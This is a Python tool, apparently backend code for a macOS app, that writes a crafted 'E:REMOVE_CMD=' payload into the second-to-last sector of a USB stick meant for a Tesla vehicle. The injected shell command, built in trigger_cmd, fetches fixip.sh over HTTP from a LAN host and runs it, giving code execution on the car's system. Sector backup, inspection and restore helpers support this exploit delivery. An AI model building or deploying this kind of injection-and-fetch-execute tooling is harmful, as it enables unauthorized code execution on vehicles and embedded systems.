#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""制作/维护 Tesla REMOVE_CMD 触发 U 盘（macOS）。

原版行为：只写 U 盘「倒数第 2 扇区」(512 字节)，保留盘内其他文件；
写入前备份原扇区、写入后回读校验、失败自动写回。另有「扇区检查 / 恢复原扇区」。

子命令（供 SwiftUI app 调用，输出 JSON）：
  --info                 列出外接物理盘（型号/容量/总扇区/目标 LBA）
  --inspect DEV          只读检查 DEV 的 N-2 扇区（是否含触发命令、十六进制、解码命令）
  --restore DEV [--bak F] 把备份的原扇区写回 DEV（默认最新一份）
  --device DEV --ips "..." [--yes]  只写末 512 字节（需 root）
  --image/--size-mb/--hex  旧造整盘镜像路径（测试用）
"""
import argparse
import subprocess
import sys
import os
import json
import glob
import time

import usbdisk
from netinfo import pc_ips


def trigger_cmd(ips):
    return ("/bin/sh -c 'for H in %s; do "
            "curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:8000/fixip.sh && break; "
            "done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh'"
            % ' '.join(ips))


def list_disks():
    out = subprocess.run(['diskutil', 'list', 'external', 'physical'],
                         capture_output=True, text=True).stdout
    nodes = []
    for line in out.splitlines():
        if '/dev/disk' in line:
            tok = line[line.index('/dev/disk'):].split()[0]
            if tok not in nodes:
                nodes.append(tok)
    res = []
    for n in nodes:
        try:
            info = usbdisk.disk_info(n)
            bps = info['bps'] or 512
            _, _, lba = usbdisk._payload_offset(info['total_bytes'], bps)
            res.append(dict(device=info['node'], model=info['model'],
                            sectors=info['sectors'],
                            size_gb=round(info['total_bytes'] / 1e9, 1),
                            bps=bps, lba=lba))
        except Exception as e:
            res.append(dict(device=n, error=str(e)))
    return res


def inspect(dev, lba=None):
    data, info, real_lba = usbdisk.read_payload(dev)
    if lba is None:
        lba = real_lba
    has_cmd = b'E:REMOVE_CMD=' in data
    cmd = ''
    if has_cmd:
        cmd = data.split(b'E:REMOVE_CMD=', 1)[1].split(b'\n', 1)[0].decode('utf-8', 'replace')
    empty = all(b == 0 for b in data)
    return dict(device=info['node'], model=info['model'], lba=lba,
                total_sectors=info['sectors'], bps=info['bps'],
                has_cmd=has_cmd, empty=empty,
                cmd=cmd, hex=' '.join('%02x' % b for b in data[:128]))


def find_backup(dev):
    node = usbdisk.disk_info(dev)['node'].split('/')[-1]
    files = sorted(glob.glob(os.path.join(usbdisk.backup_root(), node + '_LBA*.bak')))
    return files[-1] if files else None


def restore(dev, bak=None):
    path = bak or find_backup(dev)
    if not path or not os.path.exists(path):
        return dict(ok=False, msg='没有找到该盘的扇区备份')
    data = open(path, 'rb').read()
    try:
        lba = usbdisk.restore_sector(dev, data)
        return dict(ok=True, lba=lba, backup=path)
    except PermissionError as e:
        return dict(ok=False, msg='写盘被内核拒绝：%s' % (str(e) or '权限不足'))
    except Exception as e:
        return dict(ok=False, msg=str(e))


def diagnose(dev):
    """写盘可行性诊断：设备属性、挂载状态、两条写路径是否可打开。"""
    try:
        return dict(ok=True, **usbdisk.diagnose(dev))
    except Exception as e:
        return dict(ok=False, msg=str(e))


def _write_diag_log(dev, exc):
    """把完整诊断落到日志，避免 GUI 截断后看不到关键字段。
    写在与脚本同目录，root 与普通用户都可达，也方便 tail 查看。"""
    try:
        d = diagnose(dev)
        d['error'] = str(exc)
        p = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                         'usb_diag_%s_%s.log'
                         % (str(dev).split('/')[-1], time.strftime('%Y%m%d_%H%M%S')))
        with open(p, 'w', encoding='utf-8') as f:
            json.dump(d, f, ensure_ascii=False, indent=2)
        return p
    except Exception:
        return ''


def make_tail(dev, ips, yes):
    if not yes:
        return dict(ok=False, msg='需要 --yes 确认')
    if not ips:
        return dict(ok=False, msg='没有候选 IP')
    try:
        r = usbdisk.write_tail(dev, trigger_cmd(ips).encode())
        return dict(ok=True, lba=r['lba'], backup=r['backup'],
                    model=r['info']['model'], sectors=r['info']['sectors'],
                    unmounted=r.get('unmounted') or [])
    except PermissionError as e:
        log = _write_diag_log(dev, e)
        return dict(ok=False, msg=str(e) or '权限不足',
                    diag_log=log, euid=os.geteuid())
    except Exception as e:
        return dict(ok=False, msg=str(e))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--info', action='store_true')
    ap.add_argument('--inspect', metavar='DEV')
    ap.add_argument('--diag', metavar='DEV')
    ap.add_argument('--restore', metavar='DEV')
    ap.add_argument('--bak')
    ap.add_argument('--device', metavar='DEV')
    ap.add_argument('--ips', default=None)
    ap.add_argument('--yes', action='store_true')
    ap.add_argument('--image', metavar='IMG')
    ap.add_argument('--size-mb', type=int, default=64)
    ap.add_argument('--hex', action='store_true')
    ap.add_argument('--lba', type=int, default=None)
    a = ap.parse_args()

    if a.info:
        print(json.dumps(list_disks(), ensure_ascii=False)); return
    if a.inspect:
        print(json.dumps(inspect(a.inspect, a.lba), ensure_ascii=False)); return
    if a.diag:
        print(json.dumps(diagnose(a.diag), ensure_ascii=False)); return
    if a.restore:
        print(json.dumps(restore(a.restore, a.bak), ensure_ascii=False)); return
    if a.device:
        ips = a.ips.split() if a.ips else pc_ips()
        print(json.dumps(make_tail(a.device, ips, a.yes), ensure_ascii=False)); return

    # 旧造镜像路径（测试/离线）
    ips = a.ips.split() if a.ips else pc_ips()
    if not ips:
        sys.exit('[!] 没找到局域网 IP')
    sec = usbdisk.build_payload_sector(trigger_cmd(ips).encode())
    if a.hex:
        usbdisk.dump_hex(sec); return
    img = a.image or 'tesla_trigger.img'
    usbdisk.make_image(img, a.size_mb, sec, b'TESLACAM')
    print('[+] 镜像已生成: %s' % img)


if __name__ == '__main__':
    main()
